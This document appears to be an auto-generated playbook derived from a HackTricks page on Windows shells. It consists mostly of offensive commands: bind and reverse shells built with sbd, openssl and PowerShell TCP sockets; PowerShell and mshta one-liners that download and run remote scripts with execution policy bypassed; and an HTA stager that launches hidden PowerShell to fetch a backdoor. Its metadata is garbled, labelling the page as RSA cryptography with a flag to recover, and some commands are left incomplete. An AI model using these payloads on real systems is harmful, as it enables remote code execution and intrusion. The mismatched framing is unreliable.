# Shells - Windows

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-39E3687380B10531`
> Repository: shishirsub10/hacktricks
> Original path: generic-methodologies-and-resources/shells/windows.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/shells/windows.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

The page lolbas-project.github.io is for Windows like https://gtfobins.github.io/ is for linux.\ Obviously, there aren't SUID files or sudo privileges in Windows, but it's useful to know how some binaries can be (ab)used to perform some kind of unexpected actions like execute arbitrary code.

## Concept

The page lolbas-project.github.io is for Windows like https://gtfobins.github.io/ is for linux.\ Obviously, there aren't SUID files or sudo privileges in Windows, but it's useful to know how some binaries can be (ab)used to perform some kind of unexpected actions like execute arbitrary code.

## Objective

Reproduce the documented solution for Shells - Windows and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- SBD
- OpenSSH
- OpenSSH (command 2)
- Powershell

## Tools

netcat, python, file, openssl, impacket

## Phases

### analysis: SBD

sbd is a portable and secure Netcat alternative. It works on Unix-like systems and Win32. With features like strong encryption, program execution, customizable source ports, and continuous reconnection, sbd provides a versatile solution for TCP/IP communication. For Windows users, the sbd.exe version from the Kali Linux distribution can be used as a reliable replacement for Netcat.

**Expected:** # Victims machine
sbd -l -p 4444 -e bash -v -n
listening on port 4444

# Atackers
sbd {target_ip} 4444
id
uid=0(root) gid=0(root) groups=0(root)

### analysis: OpenSSH

Attacker (Kali) Victim

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port  #Here you will be able to introduce the commands
openssl s_server -quiet -key key.pem -cert cert.pem -port  #Here yo will be able to get the response
```

### analysis: OpenSSH (command 2)

Attacker (Kali) Victim

```bash
#Linux
openssl s_client -quiet -connect :|/bin/bash|openssl s_client -quiet -connect :

#Windows
openssl.exe s_client -quiet -connect :|cmd.exe|openssl s_client -quiet -connect :
```

### exploitation: Powershell

Process performing network call: powershell.exe\ Payload written on disk: NO (_at least nowhere I could find using procmon !_) Process performing network call: svchost.exe\ Payload written on disk: WebDAV client local cache One liner: Get more info about different Powershell Shells at the end of this document

```bash
powershell -exec bypass -c "(New-Object Net.WebClient).Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;iwr('http://{target_ip}/shell.ps1')|iex"
powershell "IEX(New-Object Net.WebClient).downloadString('http://{target_ip}:8000/ipw.ps1')"
Start-Process -NoNewWindow powershell "IEX(New-Object Net.WebClient).downloadString('http://{target_ip}:8000/ipst.ps1')"
echo IEX(New-Object Net.WebClient).DownloadString('http://{target_ip}:8000/PowerUp.ps1') | powershell -noprofile
```

### exploitation: Powershell (command 2)

Process performing network call: powershell.exe\ Payload written on disk: NO (_at least nowhere I could find using procmon !_) Process performing network call: svchost.exe\ Payload written on disk: WebDAV client local cache One liner: Get more info about different Powershell Shells at the end of this document

```bash
powershell -exec bypass -f \\webdavserver\folder\payload.ps1
```

### exploitation: Powershell (command 3)

Process performing network call: powershell.exe\ Payload written on disk: NO (_at least nowhere I could find using procmon !_) Process performing network call: svchost.exe\ Payload written on disk: WebDAV client local cache One liner: Get more info about different Powershell Shells at the end of this document

```bash
$client = New-Object System.Net.Sockets.TCPClient("{target_ip}",80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

### analysis: Mshta

From here

```bash
mshta vbscript:Close(Execute("GetObject(""script:http://webserver/payload.sct"")"))
```

### analysis: Mshta (command 2)

From here

```bash
mshta http://webserver/payload.hta
```

### analysis: Mshta (command 3)

From here

```bash
mshta \\webdavserver\folder\payload.hta
```

### exploitation: **Example of hta-psh reverse shell (use hta to download and execute PS backdoor)**

You can download & execute very easily a Koadic zombie using the stager hta

Documented artifact:
CreateObject("WscrIpt.SheLL").Run "powershell -ep bypass -w hidden IEX (New-ObjEct System.Net.Webclient).DownloadString('http://{target_ip}:8080/1.ps1')"

### analysis: hta example

From here

Documented artifact:

        var c = "cmd.exe /c calc.exe"; 
        new ActiveXObject('WScript.Shell').Run(c);

self.close();

### analysis: **mshta - sct**

From here

Documented artifact:

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `generic-methodologies-and-resources/shells/windows.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/shells/windows.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
